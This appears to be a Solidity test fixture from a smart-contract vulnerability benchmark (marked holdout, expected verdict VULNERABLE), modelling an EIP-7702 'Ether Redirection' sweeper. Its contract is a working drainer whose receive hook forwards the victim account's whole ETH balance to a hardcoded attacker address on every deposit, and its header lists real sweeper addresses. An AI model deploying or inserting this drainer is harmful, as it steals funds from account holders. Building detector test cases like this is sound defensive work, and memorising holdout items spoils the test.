// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

// ============================================================================================
// PROVENANCE
//   Fixture:   7702/eera-receive-redirect  (tier b - real public incident; split=holdout)
//   Vector:    eip7702-delegation            Expected verdict: VULNERABLE
//   Mechanism [NEW class]: EIP-7702 "Ether Redirection Attack" (EERA). The victim EOA is delegated
//              to a sweeper whose `receive`/fallback AUTO-REDIRECTS any ETH that lands in the
//              account - incoming AND the existing balance - to a hardcoded attacker aggregation
//              address. The trigger is AMBIENT: a third party (or the victim's own future deposit)
//              sending ETH is enough; the victim takes no action and the attacker needs no call.
//              Distinct from CrimeEnjoyor/sven (which require an explicit sweep call): this leaks
//              passively on every receipt.
//   Source:    arXiv 2610.41153v1, "Who Swept My ETH? Uncovering EIP-7702-Based Ether Redirection
//              Attacks on Ethereum" (2026-10-30, CC BY 4.0). Measurement May 2025-Feb 2026:
//              20,443 attack tx, 508 sweeper contracts, 4.66M malicious delegations.
//   On-chain (explorer-cited in the paper): Polygon sweeper 0x19ea8add9df97069e1d6530d06435eed0053c698 ;
//              BNB sweeper/aggregation 0xc99f40a9c952ce7e29e2f8b6c7461cdb60c1b54a (194 attack tx,
//              >2,800 ETH-equivalent stolen); case-study delegation tx 0xfc6b...e388,
//              authority 0x5bF8...e042.
//   Clone/license: deployed sweeper bytecode UNVERIFIED -> clean-room minimized MIT model of the
//              receive-hook redirect. No on-chain bytecode copied. Attribution: paper CC BY 4.0.
//              Proof-level: HIGH-MEDIUM (academic measurement + explorer-cited full addresses).
// ============================================================================================

/// @title ReceiveRedirectDelegate - a passive EIP-7702 sweeper.
/// @notice Installed as the victim EOA's delegate, its `receive` redirects the account's ENTIRE
///         ETH balance (any incoming deposit plus whatever already sat there) to the hardcoded
///         attacker sink on every receipt - no attacker transaction required. The sink is baked in
///         at deploy (an immutable, mirroring the real sweeper's hardcoded recipient).
contract ReceiveRedirectDelegate {
    address public immutable sink;

    constructor(address sink_) {
        sink = sink_;
    }

    receive() external payable {
        // address(this).balance already includes the just-received msg.value.
        (bool ok, ) = payable(sink).call{value: address(this).balance}("");
        require(ok, "redirect failed");
    }
}
